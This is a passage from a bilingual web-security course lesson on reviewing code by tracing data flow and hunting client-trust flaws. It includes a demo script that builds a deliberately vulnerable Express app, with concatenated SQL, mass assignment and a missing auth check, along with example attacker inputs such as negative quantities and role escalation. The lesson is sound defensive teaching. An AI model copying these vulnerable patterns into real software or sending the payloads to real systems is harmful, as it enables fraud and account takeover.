<em>Short answer:</em> That is mass assignment (client trust): even though the user is authenticated, passing raw <code>req.body</code> lets them inject fields like <code>role: "admin"</code>, <code>emailVerified: true</code>, or <code>balance</code>. Fix it by validating and picking an explicit allow-list of editable fields (e.g., <code>displayName</code>, <code>bio</code>), never spreading raw <code>req.body</code> into ORM writes, and adding an automated test that sends <code>role: "admin"</code> and asserts the role stays unchanged. (You will practice more security interview questions in <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">Lesson 10.4</a>.)</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four local demos in order: <code>node chay/sec-10-3-ra-soat/01-dataflow-map.mjs</code>, <code>node chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code>, <code>node chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>. Compare the final wallet balances and remaining objects between Demo 2 and Demo 3.</li>
<li>Make a local copy of <code>chay/sec-10-3-ra-soat/02-audit-client-trust-vuln.mjs</code> and add a 7th client-trust flaw: a <code>POST /api/orders</code> field <code>discountPercent</code> read directly from <code>req.body</code> that lets an attacker pass <code>discountPercent: 100</code> (or <code>150</code>!). Reproduce the attack locally against <code>127.0.0.1</code>.</li>
<li>In a local copy of <code>chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>, add an 8th regression test <code>REV-08</code> that sends <code>{ productId: 'book-sec', quantity: 1, discountPercent: 100 }</code> and asserts the server ignores <code>discountPercent</code> and still charges the full <code>200000</code> (or validates only server-side coupon codes).</li>
<li>Pick one real route file from your own Node/Express or Next.js project (such as your SWP391 project or personal site) and walk through the 6-checkpoint map in Section 6: write down every <code>req.body</code>/<code>req.query</code>/<code>req.params</code> field and verify where its source of truth lives.</li>
</ol>
<p><strong>Done when:</strong> Your modified regression suite passes <code>8/8</code> tests (including <code>REV-08</code>), and you have a written data-flow note for at least one real route in your own codebase (ready for the full 10-bug capstone hunt in <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Lesson 11.1</a>).</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Source (taint source)</span><span class="v">Any entry point where untrusted external data enters your application (<code>req.body</code>, <code>req.query</code>, <code>req.params</code>, headers, cookies, uploaded files).</span></div>
<div class="kv"><span class="k">Sink (sensitive sink)</span><span class="v">A high-impact operation (SQL query, wallet debit, object deletion, presigned URL creation, HTML render, outbound HTTP call) where untrusted data can cause damage.</span></div>
<div class="kv"><span class="k">Trust boundary</span><span class="v">The dividing line between untrusted actors (browser, mobile app, external API) and your server's trusted execution logic.</span></div>
<div class="kv"><span class="k">Client trust</span><span class="v">A vulnerability class where the server relies on values controlled by the client (price, quantity sign, <code>userId</code>, MIME type, object key, workflow status) instead of deriving them on the server.</span></div>
<div class="kv"><span class="k">Forward &amp; backward tracing</span><span class="v">Two complementary review techniques: walking forward from input sources to sinks, and walking backward from dangerous sinks to every caller.</span></div>
<div class="kv"><span class="k">Second-order bug</span><span class="v">A flaw where untrusted client data is stored in the database first and later trusted unsafely by a cron job, export task, or admin view.</span></div>
<div class="kv"><span class="k">TOCTOU / Race condition</span><span class="v">Time-of-Check to Time-of-Use: a window between checking a condition (like wallet balance) and updating it, exploitable by concurrent requests.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Never review a real codebase alphabetically; map entrypoints and auth middleware first, then focus human attention on high-risk sources and sinks.</li>
<li>Combine forward tracing (from <code>req.body</code>/<code>query</code>/<code>params</code> to sinks) with backward tracing (from sensitive sinks to every sibling caller) so no second route slips past your guard.</li>
<li>Automated scanners miss business-logic and client-trust flaws: always make the server and database the single source of truth for prices, actor identity, object ownership, MIME types, and workflow state.</li>
<li>Never trust browser validation, hidden fields, comments claiming "checked everywhere," or stale cached state when making security or privacy decisions.</li>
<li>Remember second-order trust (cron jobs reading user-supplied DB columns) and atomic SQL updates to prevent balance/coupon race conditions.</li>
<li>Close every manual review finding by writing a minimal local PoC, fixing the root cause across all sibling paths, and adding a permanent <code>node:test</code> regression test.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">
  <span class="lc-ico">🎯</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 10.4 — Security interview questions</span><span class="lc-sub">Turn everything you reviewed and fixed across Chapters 1–10 into crisp, structured answers for OJT and backend interviews.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🏁</span>
  <span class="lc-body"><span class="lc-title">Apply this in Capstone: 11.1 — Finding the ten vulnerabilities</span><span class="lc-sub">Put data-flow tracing and client-trust hunting straight to work on the deliberately vulnerable clinic-booking capstone app.</span></span>
</a>
<a class="link-card" href="/courses/doc-code-cu-va-refactor">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Related course: Legacy Code — Reading, Testing and Refactoring</span><span class="lc-sub">Sharpen your ability to navigate unfamiliar multi-file codebases safely and wrap risky logic in tests before changing it.</span></span>
</a>
<a class="link-card" href="/courses/agile-teamwork">
  <span class="lc-ico">🤝</span>
  <span class="lc-body"><span class="lc-title">Related course: Software Teamwork — Agile, Scrum &amp; Code Review</span><span class="lc-sub">Learn PR review etiquette, CODEOWNERS workflows, and how engineering teams collaborate on code reviews in production.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official Standard</span><span class="lc-sub">Reference A01:2025 Broken Access Control, A05:2025 Injection, A06:2025 Insecure Design, and A10:2025 Mishandling of Exceptional Conditions while auditing code.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Official OWASP checklist of Node.js server-side hardening patterns to cross-check during manual code review.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Node.js Docs — Built-in Test Runner (node:test)</span><span class="lc-sub">Official reference for turning every manual code-review finding into a zero-dependency automated regression test.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 10 · Bài 10.3 · Rà soát bảo mật cho dự án của bạn</span>
<h2>Máy quét bắt mẫu lỗi quen; đọc luồng dữ liệu mới bắt được mọi chỗ code đang tin client</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1</a> bạn đã biến checklist bảo mật thành lệnh chạy thật, còn ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a> bạn đã dùng các công cụ quét tự động như Semgrep, CodeQL và OWASP ZAP. Thế nhưng rất nhiều lỗ hổng gây thiệt hại nặng nhất trong ứng dụng web thật lại cho ra <em>không một dòng cảnh báo nào</em> từ máy quét: mã TypeScript sạch đẹp, SQL tham số hoá chuẩn chỉnh, có middleware đăng nhập đầy đủ — nhưng backend lại âm thầm tin giá tiền, mã người dùng, khoá tệp (object key) hoặc cờ trạng thái thanh toán do trình duyệt gửi lên. Trong bài này, bạn sẽ học quy trình bài bản để rà soát một codebase (kho mã nguồn) lạ chỉ trong vài phút bằng cách <strong>đi theo luồng dữ liệu (nguồn &rarr; ranh giới tin cậy &rarr; chốt chặn &rarr; đích nguy hiểm)</strong>, săn 6 nhóm lỗi <strong>tin client (client trust)</strong> hay gặp nhất, chạy 4 demo thật ngay trên máy (lập bản đồ, khai thác, vá tận gốc và khoá lỗi bằng <code>node:test</code>), và nắm cách các đội kỹ thuật thực sự review bảo mật trên Pull Request.</p>

<h3>1. Vì sao không thể đọc một repo thật từ dòng 1 — mô hình kiểm toán viên siêu thị</h3>
<p>Hãy tưởng tượng bạn được giao kiểm toán một siêu thị có hàng chục nghìn mặt hàng. Không ai đứng ở kệ số 1, đọc từng mã vạch theo thứ tự bảng chữ cái rồi hy vọng phát hiện gian lận ở kệ thứ 50.000 — làm vậy 20 phút là hoa mắt bỏ cuộc, còn kẻ gian thì đang rút tiền ngay quầy thu ngân. Kiểm toán viên thật làm đúng hai việc: thứ nhất, <strong>đi theo dòng tiền và dòng hàng</strong> (cửa nhập kho &rarr; quầy thu ngân &rarr; két sắt); thứ hai, <strong>soi thật kỹ mọi chỗ nhân viên tin lời khách tự khai</strong> (khách tự viết nhãn giá dán lên túi rau, khách tự đưa phiếu giảm giá tự in, hay khách nói <em>"anh là quản lý cửa hàng, mở két cho anh"</em>).</p>
<p>Rà soát một codebase thật cũng y hệt như vậy. Dù bạn mở repo đồ án nhóm SWP391 của bạn cùng lớp hai ngày trước khi nộp, tiếp quản một dịch vụ Express + Prisma (thư viện ORM nối mã Node.js với bảng SQL) cũ lúc đi thực tập OJT, hay duyệt Pull Request của đồng đội, cách đọc từng tệp từ <code>src/a.ts</code> tới <code>src/z.ts</code> chắc chắn thất bại. Phần lớn lỗ hổng nghiêm trọng đều nằm trên một đoạn đường ngắn: <strong>dữ liệu chưa tin cậy đi vào từ bên ngoài</strong>, vượt qua <strong>ranh giới tin cậy (trust boundary — đường phân cách giữa client và server của bạn)</strong>, rồi chạm vào một <strong>hành động nhạy cảm (sensitive sink)</strong> như trừ tiền, sửa bản ghi CSDL, xoá tệp, cấp quyền hoặc gọi API khác mà server không kiểm lại chủ sở hữu, tính hợp lệ và luật nghiệp vụ.</p>
<p><strong>Nếu bạn chỉ tin vào máy quét tự động thì sao?</strong> Hãy hình dung một tuyến tạo đơn hàng viết rất sạch bằng Prisma (không hề có SQL injection) và có gắn <code>requireAuth</code> (chưa đăng nhập trả <code>401</code>). Nhưng bên trong hàm xử lý lại tính <code>const total = req.body.unitPrice * req.body.quantity</code> mà không tra giá từ CSDL và không chặn số âm. Semgrep thấy Prisma an toàn nên báo xanh. ZAP thử gọi không token thấy <code>401</code> nên đi qua. Một kẻ xấu mở DevTools của trình duyệt, sửa <code>quantity</code> từ <code>1</code> thành <code>-3</code>, thế là số dư ví của hắn <em>tăng thêm</em> thay vì bị trừ. Chỉ người rà soát đi theo luồng dữ liệu và đặt câu hỏi <em>"<code>unitPrice</code> và <code>quantity</code> này đến từ đâu?"</em> mới chặn được trước khi lên production.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Lập bản đồ điểm vào &amp; xác thực</span><span class="lz-d">Liệt kê mọi route HTTP, Server Action của Next.js, sự kiện WebSocket và cron job. Gắn cờ ngay mọi đường dẫn thiếu middleware xác thực hoặc phân quyền quản trị.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Đánh dấu Nguồn &amp; Đích</span><span class="lz-d">Khoanh vùng chỗ dữ liệu client đi vào (<code>req.body</code>, <code>query</code>, <code>params</code>, <code>headers</code>, upload) và chỗ hành động nhạy cảm diễn ra (SQL, ví tiền, tệp, vai trò).</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Đi theo luồng dữ liệu</span><span class="lz-d">Truy vết xuôi từ dữ liệu bẩn tới đích VÀ truy vết ngược từ đích nguy hiểm lên xem mọi nơi gọi nó có đi qua cùng một chốt kiểm không.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Săn chỗ tin client &amp; trạng thái cũ</span><span class="lz-d">Tự hỏi: điều gì xảy ra nếu kẻ xấu sửa trường này, gửi ID/key của người khác, gửi số âm, nhảy cóc bước thanh toán hoặc dùng lại trạng thái cũ?</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Chứng minh, vá tận gốc &amp; khoá bằng test</span><span class="lz-d">Viết bản tái hiện tối thiểu cục bộ (PoC — đoạn mã nhỏ chứng minh lỗi khai thác được), đưa chân lý về server/CSDL, rồi thêm test hồi quy để lỗi không bao giờ quay lại.</span></div>
</div>

<h3>2. Góc kẻ xấu: các sự cố thật và phát hiện trên dự án sinh viên mà rà soát bằng mắt mới thấy</h3>
<p>Kẻ tấn công cực kỳ thích những chỗ lập trình viên nghĩ thầm "giao diện đã kiểm rồi" hay "chỉ UI của mình mới gửi trường đó". Cả các sự cố công bố công khai lẫn các phát hiện thật trên dự án sinh viên đều cho thấy cái giá của việc tin client và bỏ sót nhánh mã:</p>
<ul>
<li><strong>Sự cố Mass Assignment (gán hàng loạt) tại GitHub (tháng 3/2012 — công bố chính thức trên GitHub Blog):</strong> Một nhà nghiên cứu bảo mật đã chứng minh bộ xử lý form Rails của GitHub nhận nguyên gói tham số từ client khi thêm khoá SSH công khai (public key), cho phép gửi thêm tham số <code>public_key[user_id]</code> để gắn public key của mình vào tài khoản người khác (chủ tổ chức Rails), từ đó được quyền push thẳng vào repo của họ (chứng minh bằng cách push lên kho <code>rails/rails</code>). GitHub công bố bài tổng kết sự cố trong tháng 3/2012 xác nhận nguyên nhân gốc là tin nguyên tham số từ client thay vì giới hạn bằng danh sách trắng trường cho phép ở server (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Bài 3.3</a>).</li>
<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> Một lỗ hổng SQL injection (tiêm SQL) nghiêm trọng trong phần mềm truyền tệp doanh nghiệp phổ biến cho phép kẻ tấn công từ xa chưa đăng nhập thực thi SQL tuỳ ý và chiếm quyền hệ thống. Việc truy vết luồng dữ liệu từ header/tham số HTTP đi qua nhiều lớp trung gian tới câu truy vấn CSDL chính là kỹ thuật cốt lõi để phát hiện đường tiêm ẩn sâu qua nhiều tệp (<a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a>, <strong>A05:2025 Injection</strong>, trước là A03:2021).</li>
<li><strong>Lỗi vượt qua Middleware phân quyền của Next.js (tháng 3/2025 — <code>CVE-2025-29927</code>, <code>GHSA-f82v-jwr5-mffw</code>):</strong> Trên các phiên bản dính lỗi, kẻ xấu gửi header <code>x-middleware-subrequest</code> tạo riêng có thể khiến ứng dụng bỏ qua tệp <code>middleware.ts</code>. Khi rà soát một codebase Next.js thật, đừng bao giờ đọc xong <code>middleware.ts</code> rồi dừng — hãy lần ngược từ từng Route Handler và Server Action để chắc chắn chính mỗi handler đều tự kiểm phiên và quyền sở hữu (<strong>A01:2025 Broken Access Control</strong>).</li>
</ul>

<div class="note-ct"><strong>Bốn phát hiện thật từ một dự án sinh viên đang chạy production (bắt được nhờ đọc mã và dựng lại trong lab):</strong>
<ul>
<li><strong>1. Hai luồng URL ký sẵn (presigned URL) và khoá tệp không kiểm chủ (phát hiện khi soạn khoá Object Storage, tái hiện trên MinIO lab, chưa thấy khai thác trên production):</strong> Trong mã nguồn có hẳn dòng comment ghi rằng các tệp nguy hiểm đã bị <em>"chặn trên mọi đường tải lên"</em>. Nhưng khi truy vết toàn bộ điểm vào tải tệp, lại lộ ra hai luồng URL ký sẵn mới (<code>POST /files/presign</code> và <code>presignAttachment</code>) ký nguyên kiểu <code>ContentType</code> do client khai (cho phép tải lên nội dung chủ động như <code>HTML</code>/<code>SVG</code>/<code>JS</code>) mà không đi qua <code>assertSafeUploadType</code>. Nặng hơn, tuyến <code>/files/upload/presign-r2/complete</code> chỉ kiểm regex <code>^video/...</code> trên <code>key</code> do client gửi mà không kiểm chủ sở hữu, khiến tác vụ dọn hàng chờ hết hạn trong <code>cron.service.ts</code> có thể xoá object của người khác. <em>Bài học rà soát:</em> đừng tin dòng comment — hãy truy vết <strong>mọi</strong> nơi gọi cùng một đích nguy hiểm và kiểm chủ sở hữu ở cả API lẫn cron job.</li>
<li><strong>2. Gộp tài khoản OAuth giữ lại mật khẩu của kẻ đăng ký trước (phát hiện khi đọc mã nguồn, chưa xảy ra thật):</strong> Trong <code>oauthRegister</code>, nếu kẻ xấu đăng ký trước bằng email người khác + mật khẩu của hắn (chưa xác thực email nên đăng nhập bị chặn), rồi sau đó chủ thật của email đăng nhập bằng Google/Facebook/Apple, mã gộp hai tài khoản lại, đặt <code>emailVerified: true</code> nhưng <em>giữ nguyên mật khẩu cũ</em> — khiến mật khẩu kẻ xấu lập trước bỗng đăng nhập được (kiểu tấn công chiếm tài khoản trước — "pre-account hijacking"). Máy quét tĩnh không bao giờ báo lỗi này; chỉ người đọc luồng chuyển trạng thái tài khoản mới thấy.</li>
<li><strong>3. Danh sách quyền riêng tư bị cũ khi ngắt kết nối WebSocket (tái hiện trong lab):</strong> Socket nhắn tin chốt danh sách người nhận trạng thái hoạt động ngay lúc nối; khi A chặn B giữa phiên rồi A đóng app, hàm xử lý ngắt kết nối vẫn phát tin "A vừa offline" cho B vì tin vào dữ liệu cất sẵn thay vì kiểm lại luật chặn ngay lúc gửi.</li>
<li><strong>4. Lệch luật kiểm mật khẩu giữa app iOS và máy chủ khi đăng ký:</strong> App iOS bật sáng nút "Tạo tài khoản" ở ngưỡng 8 ký tự trong khi tuyến đăng ký trên máy chủ đòi 12 ký tự kèm hoa/thường/số/ký hiệu. Kiểm hợp lệ ở client chỉ để làm trải nghiệm người dùng (UX) mượt hơn; luật thật luôn nằm ở server và client phải chép đúng luật server chứ không tự đặt ngưỡng riêng.</li>
</ul>
</div>

<h3>3. Đi theo luồng dữ liệu: Nguồn &rarr; Ranh giới tin cậy &rarr; Chốt chặn &rarr; Đích nguy hiểm</h3>
<p>Kỹ thuật rà soát theo luồng dữ liệu (data-flow review) biến một repo hàng trăm tệp thành một đường ống rõ ràng. Mỗi khi mở một route hay service, hãy hình dung bốn tầng xếp từ ngoài vào trong:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 · Nguồn chưa tin cậy (Untrusted Sources)</span><span class="lz-v">Mọi thứ người gọi có thể tự sửa bằng DevTools, <code>curl</code> hoặc proxy: <code>req.body</code>, <code>req.query</code>, <code>req.params</code>, <code>req.headers</code> (trừ header do proxy đáng tin ghi đè), <code>req.cookies</code>, tên tệp tải lên, kiểu MIME <code>Content-Type</code> (nhãn định dạng tệp như <code>image/png</code> hay <code>text/html</code>), và dữ liệu webhook trước khi xác minh chữ ký.</span></div>
<div class="lz-layer"><span class="lz-k">2 · Ranh giới tin cậy (Trust Boundary)</span><span class="lz-v">Đúng điểm dữ liệu từ mạng đi vào tiến trình server của bạn. Qua vạch này chỉ có một quy tắc cứng: <strong>không thứ gì ở Tầng 1 được tin</strong> cho tới khi được phân tích, kiểm hợp lệ và gắn với danh tính xác thực ở server.</span></div>
<div class="lz-layer"><span class="lz-k">3 · Chốt chặn &amp; Chân lý ở server (Guards &amp; Server Truth)</span><span class="lz-v">Xác thực phiên (<code>session.userId</code> kiểm qua cookie ký số hoặc JWT — thẻ xác thực có chữ ký mang các trường như <code>userId</code>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3</a> — kèm số phiên bản), phân quyền (vai trò + chủ sở hữu từng bản ghi), danh sách trắng trường cho phép, tra cứu trực tiếp từ CSDL (giá bán, hạn mức, trạng thái đơn), và các hàm gác cổng dùng chung (<code>safePresignContentType</code>, <code>keyBelongsToUser</code>).</span></div>
<div class="lz-layer"><span class="lz-k">4 · Đích nhạy cảm (Sensitive Sinks)</span><span class="lz-v">Những hành động gây hậu quả thật nếu dữ liệu chưa lọc chạm tới: câu truy vấn SQL/ORM, cộng trừ ví tiền, lệnh <code>DELETE</code>/xoá tệp lưu trữ, ký URL upload, gọi HTTP ra ngoài (<code>fetch</code>/SSRF — lừa server gọi hộ tới URL nội bộ, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>), chèn HTML, chạy <code>child_process</code>, và đổi quyền/mật khẩu.</span></div>
</div>

<p>Kỹ sư giàu kinh nghiệm luôn kết hợp <strong>hai chiều truy vết</strong> để không lọt bất kỳ nhánh nào giữa các tệp:</p>
<ul>
<li><strong>Truy vết xuôi (Forward tracing — Nguồn &rarr; Đích):</strong> Bắt đầu từ một hàm route (ví dụ <code>POST /api/orders</code>), lần theo từng trường lấy từ <code>req.body</code>, <code>req.query</code>, <code>req.params</code> đi qua service, hàm phụ trợ, lệnh ghi CSDL và tác vụ nền. Ở mỗi chặng tự hỏi: <em>"Trường này đã được kiểm kiểu và miền giá trị chưa? Nó có thể là object lạ, số âm, chuỗi rỗng hay ID của người khác không?"</em></li>
<li><strong>Truy vết ngược (Backward tracing — Đích &rarr; Nguồn):</strong> Bắt đầu bằng cách grep các đích nguy hiểm trên toàn bộ repo — như <code>PutObjectCommand</code>, <code>DeleteObjectCommand</code>, <code>&#36;queryRaw</code>, <code>UPDATE wallets</code>, <code>res.redirect</code>, <code>fetch(</code>, hay hàm cập nhật <code>password</code> — rồi lần ngược lên <em>mọi</em> nơi gọi nó. Truy vết ngược chính là cách tóm gọn tuyến upload thứ hai hay tuyến quản trị bị quên bỏ qua hàm bảo vệ chung!</li>
</ul>

<p>Dưới đây là bảng tra cứu nhanh <strong>6 mẫu lỗi tin client phổ biến nhất</strong> cần săn trong mọi codebase Node/Express/Next.js (ánh xạ trực tiếp vào <strong>A01:2025 Broken Access Control</strong>, <strong>A06:2025 Insecure Design</strong> và <strong>A07:2025 Authentication Failures</strong>):</p>

<table>
<thead>
<tr><th>Mẫu tin client</th><th>Đoạn mã dính lỗi trông thế nào</th><th>Kẻ xấu sẽ gửi gì</th><th>Cách vá tận gốc</th></tr>
</thead>
<tbody>
<tr><td><strong>1. Tin giá / số lượng / giảm giá từ client</strong></td><td><code>const total = req.body.unitPrice * req.body.quantity</code></td><td><code>unitPrice: 1</code> hoặc <code>quantity: -3</code> (cộng ngược tiền vào ví!)</td><td>Tra <code>unit_price</code> từ CSDL theo <code>productId</code>; ép số nguyên <code>1 &lt;= qty &lt;= max</code>; trừ tiền nguyên tử với điều kiện <code>balance &gt;= total</code></td></tr>
<tr><td><strong>2. Tin danh tính / mã chủ sở hữu từ client — IDOR</strong> (đổi ID trong request để đọc hoặc sửa dữ liệu của người khác, <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Bài 3.1</a>)</td><td><code>const payer = req.body.userId || req.user.id</code></td><td><code>userId: "u-victim"</code> kèm Bearer token (chuỗi token đăng nhập gửi trong header <code>Authorization: Bearer ...</code>) của chính kẻ xấu</td><td>Luôn lấy người thực hiện duy nhất từ phiên đã xác thực (<code>req.user.id</code>); bỏ qua <code>userId</code> client gửi</td></tr>
<tr><td><strong>3. Gán hàng loạt — Mass assignment</strong> (gửi thêm trường lạ để ghi đè cột nhạy cảm trong CSDL, <a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Bài 3.3</a>)</td><td><code>db.users.update({ data: { ...req.body } })</code></td><td><code>{"displayName":"An","role":"admin","emailVerified":true}</code></td><td>Dùng danh sách trắng đúng các trường được phép sửa (ví dụ <code>const { displayName } = parsed</code>)</td></tr>
<tr><td><strong>4. Tin kiểu tệp &amp; khoá object khi upload</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>)</td><td>Ký thẳng <code>req.body.contentType</code>; tuyến <code>complete</code> chỉ kiểm regex trên <code>key</code></td><td><code>contentType: "image/svg+xml"</code>; <code>key: "users/victim/v.mp4"</code></td><td>Cho mọi luồng upload/presign qua một hàm chuẩn hoá kiểu an toàn duy nhất; tốt nhất là server tự sinh khoá lưu trữ (UUID lưu vào CSDL) để client không bao giờ gửi key lên, và kiểm <code>keyBelongsToUser</code> ở cả API lẫn cron</td></tr>
<tr><td><strong>5. Tin trạng thái bước / thanh toán từ client</strong></td><td><code>if (req.body.clientStatus === 'PAID')</code> hoặc nhảy cóc thẳng sang bước 3</td><td>Gửi <code>clientStatus: "PAID"</code> cho một đơn hàng đang <code>PENDING</code></td><td>Kiểm trạng thái chuyển bước trên server dựa trên dòng CSDL thật + webhook thanh toán đã kiểm chữ ký</td></tr>
<tr><td><strong>6. Tin trạng thái cũ (Stale trust / gộp tài khoản)</strong></td><td>Dùng danh sách <code>socket.data</code> lưu lúc nối; gộp OAuth giữ nguyên mật khẩu cũ</td><td>Bị chặn giữa phiên vẫn nhận tin; đăng ký trước email nạn nhân trước khi nạn nhân bấm đăng nhập Google</td><td>Đọc lại luật quyền riêng tư/số phiên bản ngay lúc dùng; xoá mật khẩu cũ khi gộp OAuth vào tài khoản chưa xác thực</td></tr>
</tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nghĩ rằng "giao diện React của mình đâu có gửi trường đó nên làm sao nó tới được server."</strong> Trình duyệt là <strong>lãnh thổ do kẻ tấn công kiểm soát hoàn toàn</strong>. Bất kỳ ai cũng có thể mở tab Network, bấm <em>Copy as cURL</em>, chèn thêm <code>"role": "admin"</code>, <code>"unitPrice": 0</code> hay <code>"userId": "u-binh"</code> rồi nhấn Enter trong ba giây. Nút bị khoá (<code>disabled</code>), thẻ <code>&lt;input type="hidden"&gt;</code>, schema Zod (thư viện kiểm tra kiểu và định dạng dữ liệu TypeScript) chỉ chạy bên React, hay biến trạng thái nhiều bước nằm trong JavaScript trình duyệt hoàn toàn <strong>không</strong> có giá trị bảo vệ — chúng chỉ giúp trải nghiệm người dùng đẹp hơn. Hãy luôn rà soát mọi API như thể người gọi là một script <code>curl</code> thù địch.</p></div>

<h3>4. Thực hành Bước 1: Lập bản đồ một codebase lạ trong 10 giây</h3>
<p>Khi lần đầu mở một dự án có hàng chục tệp route, đừng đọc mò — hãy dựng ngay một <strong>Bản đồ Điểm vào &amp; Luồng dữ liệu (Entrypoint &amp; Data-Flow Map)</strong> để biết chính xác nên dồn mắt đọc ở đâu trước. Bạn có thể dùng <code>git grep</code> hoặc chạy một script Node.js nhỏ không cần cài gói, chạy giống hệt nhau trên macOS, Linux và Windows.</p>

<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho mọi demo trong bài:</strong> Toàn bộ script demo trong bài chỉ tạo thư mục tạm trong vùng tạm của hệ điều hành hoặc mở server HTTP cục bộ gắn cứng trên <code>127.0.0.1</code> (loopback — nội bộ máy mình) với CSDL SQLite trong bộ nhớ, rồi đóng và dọn sạch ngay trong <code>finally</code>. Tuyệt đối không thử khai thác, sửa giá hay dò endpoint trên bất kỳ trang web, cổng trường học hay hệ thống công ty nào bạn không sở hữu hoặc chưa có văn bản cho phép.</div>

<p>Giải thích nhanh hai cú pháp JavaScript trước khi đọc Demo 1: <code>src.matchAll(ROUTE_RE)</code> trả về bộ lặp qua mọi kết quả khớp regex kèm các nhóm bắt giữ (<code>m[1]</code> là phương thức HTTP, <code>m[2]</code> là đường dẫn route, <code>m[3]</code> là danh sách middleware); còn bước cắt comment <code>line.replace(/&#92;/&#92;/.*&#36;/, '')</code> giúp tránh việc chữ nằm trong ghi chú <code>// ...</code> gây nhiễu hàng đợi rà soát.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/01-dataflow-map.mjs</span>
<span class="tok-comment">// Dựng một codebase Express mini thật trong thư mục tạm và lập bản đồ</span>
<span class="tok-comment">// Điểm vào -&gt; Nguồn (dữ liệu client) -&gt; Đích (hành động nhạy cảm)</span>
<span class="tok-comment">// để người rà soát biết chính xác dòng nào cần đọc trước.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

function createSampleRepo(rootDir) {
  const files = {
    'src/routes/orders.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
import { db } from '../db.js';
export const router = Router();

// Route 1: Creates an order - reads price &amp; userId from req.body!
router.post('/api/orders', requireAuth, async (req, res) =&gt; {
  const { userId, productId, unitPrice, quantity } = req.body;
  const total = unitPrice * quantity;
  await db.exec('UPDATE wallets SET balance = balance - ' + total + ' WHERE user_id = ' + userId);
  res.json({ ok: true, total });
});

// Route 2: Admin export - MISSING requireAuth / requireAdmin!
router.get('/api/admin/orders/export', async (req, res) =&gt; {
  const { format } = req.query;
  res.json({ format, rows: [] });
});
&#96;.trimStart(),
    'src/routes/uploads.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
export const router = Router();

router.post('/api/uploads/presign', requireAuth, async (req, res) =&gt; {
  const { contentType, filename } = req.body;
  // Signs client-supplied contentType directly without allow-list
  const url = createPresignedUrl({ contentType, filename });
  res.json({ url });
});

router.post('/api/uploads/complete', requireAuth, async (req, res) =&gt; {
  const { key } = req.body;
  await queueCleanupJob({ key, ownerId: req.user.id });
  res.json({ queued: true });
});
&#96;.trimStart(),
    'src/routes/profile.js': &#96;
import { Router } from 'express';
import { requireAuth } from '../middleware/auth.js';
import { db } from '../db.js';
export const router = Router();

// Mass assignment: spreads whole req.body into update
router.patch('/api/profile', requireAuth, async (req, res) =&gt; {
  await db.users.update({ where: { id: req.user.id }, data: { ...req.body } });
  res.json({ ok: true });
});
&#96;.trimStart(),
    'src/routes/health.js': &#96;
import { Router } from 'express';
export const router = Router();

router.get('/api/health', (req, res) =&gt; {
  res.json({ status: 'ok' });
});
&#96;.trimStart(),
  };

  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(rootDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

function walkJsFiles(dir, baseDir = dir) {
  const out = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) out.push(...walkJsFiles(full, baseDir));
    else if (entry.name.endsWith('.js')) out.push({ full, rel: path.relative(baseDir, full) });
  }
  return out.sort((a, b) =&gt; a.rel.localeCompare(b.rel));
}

